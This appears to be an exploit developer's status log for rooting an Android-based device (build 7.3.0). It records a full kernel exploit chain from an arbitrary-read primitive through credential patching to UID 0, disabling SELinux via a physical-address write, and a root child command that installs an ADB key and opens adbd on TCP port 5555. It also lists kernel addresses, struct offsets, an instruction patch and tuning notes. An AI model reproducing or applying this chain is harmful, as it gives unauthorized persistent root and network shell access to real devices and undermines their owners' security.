# MYROOT / kernel-root status — 7.3.0 (Dec 24 2026)

## State: COMPLETE — ROOT + ADB LIVE (adb connect 192.168.137.218:5555)

End-to-end chain proven on-device, Dec 24 ~05:23:
`ARB_READ → dex launch → s2 → cred-patch (UID 0) → SELinux off → clone →
 execve → root shell → adb_keys install → setcon+setprop → ctl.restart →
 init-managed adbd on TCP:5555.`

`adb devices` → `192.168.137.218:5555 device product:bengal_515`.
`adb shell id` → `uid=2000(shell) context=kernel`. `adb root` denied
(production build) — kernel-root path is orthogonal and works.

## The two fixes that broke the deadlock (Dec 24 ~04:40–05:25)

1. **execve EFAULT** — clone child's execve("/system/bin/sh", argv) returned
   -EFAULT because the path/argv strings lived in `.rodata` inside the
   injected dex region — kernel's strncpy_from_user faulted on them in the
   child's COW mm. FIX: copy path/"-c"/command onto the child STACK
   (char pbuf[]="/system/bin/sh", cbuf[], mbuf[512]) before execve.
   Diagnosed via CH/XE markers + errno hex print (ph()).

2. **setprop denied from platform_app ctx** — `service.adb.tcp.port`/`ctl.*`
   check caller SELinux CONTEXT even as root/permissive. FIX: setcon first:
   `echo -n u:r:adbd:s0>/proc/self/attr/current;setprop service.adb.tcp.port 5555`
   `echo -n u:r:usbd:s0>/proc/self/attr/current;setprop ctl.restart adbd`
   Also: `ctl.start` is a NO-OP when init.svc.adbd=running (stale) — use
   `ctl.restart` so init respawns adbd AFTER tcp.port exists.

## Final child command (mbuf stack copy)

```
echo -1000>/proc/self/oom_score_adj;echo R>rc_out.txt;id>>rc_out.txt;
cp adbkey.pub /data/misc/adb/adb_keys;chmod 644 /data/misc/adb/adb_keys;
echo -n u:r:adbd:s0>/proc/self/attr/current;setprop service.adb.tcp.port 5555;
echo -n u:r:usbd:s0>/proc/self/attr/current;setprop ctl.restart adbd;sleep 1;
pidof adbd>>rc_out.txt;chmod 644 rc_out.txt
```

s2=2120, b64=30580 (v267). Verified: `port=0` (prop set), `svc=0` (init
running), `rcp=0` (pidof hit at +1s), `adb connect` → device.

## Key addresses (7.3.0)

- `init_task` phys `0x42b61280` (swapper comm +0x7a8 = "swapper/")
- `selinux_enforcing` phys `0x42cbd8b8` — write 0 (persists whole boot)
- DELTA `0xffffff7fc0000000` (VA = PA + DELTA)
- `g_r` = `g_b+0x7cc4`; PTE template `g_b+0x98b8`; alias `*(g_b+0x98b0)+0x10000`
- task: tasks.next +0x4d0, prev +0x4d8, pid +0x5d8, cred +0x790, comm +0x7a8
- cred: uids +0x04..0x20, caps +0x28..0x48 (×5 u64 = 0x1ffffffffff)
- adbd binary: `/apex/com.android.adbd/bin/adbd` (NOT /system/bin)
- adb_keys target: `/data/misc/adb/adb_keys`

## g_r mprotect toggle (root cause of old alternating crashes)

`g_r` ends with `csinc x2,x8,xzr,eq` (`0x9a9f0502`) toggling PROT_RW↔READ
every call. Patch to `mov x2,#3` (`0xd2800062`) BEFORE first `rp()` + icache
flush. Then one-shot `mprotect(226)` RW alias persists.

## Marker/intermittency notes

- `uid0` cred-write lands ~1-in-3 runs (phys writeback race vs getuid read);
  chain otherwise reliable: S2→OK→FK→C2→C3→SID→AB→DN.
- Silent runs (s2=1, zero markers) cluster — retry; device-state degrades
  after ~10 hits → reboot Portal to reset GPU/driver state.
- `runShellCmd` = uid 10059 always (jsuid=1 confirmed) — only s2-forked
  child inherits root cred. hubPowerCtrl is chmod 777 (any uid, NOT a root
  indicator).
- s2 landing rate: keep ≤ ~2060B where possible (larger builds observed
  landing less often — inconclusive, ~5-sample).
- `pad[1..79]` tunes b64 via gzip size; proven band ~30476–30616.
- Marker greps must be anchored (`^CH$`) — substring matches false-positive.
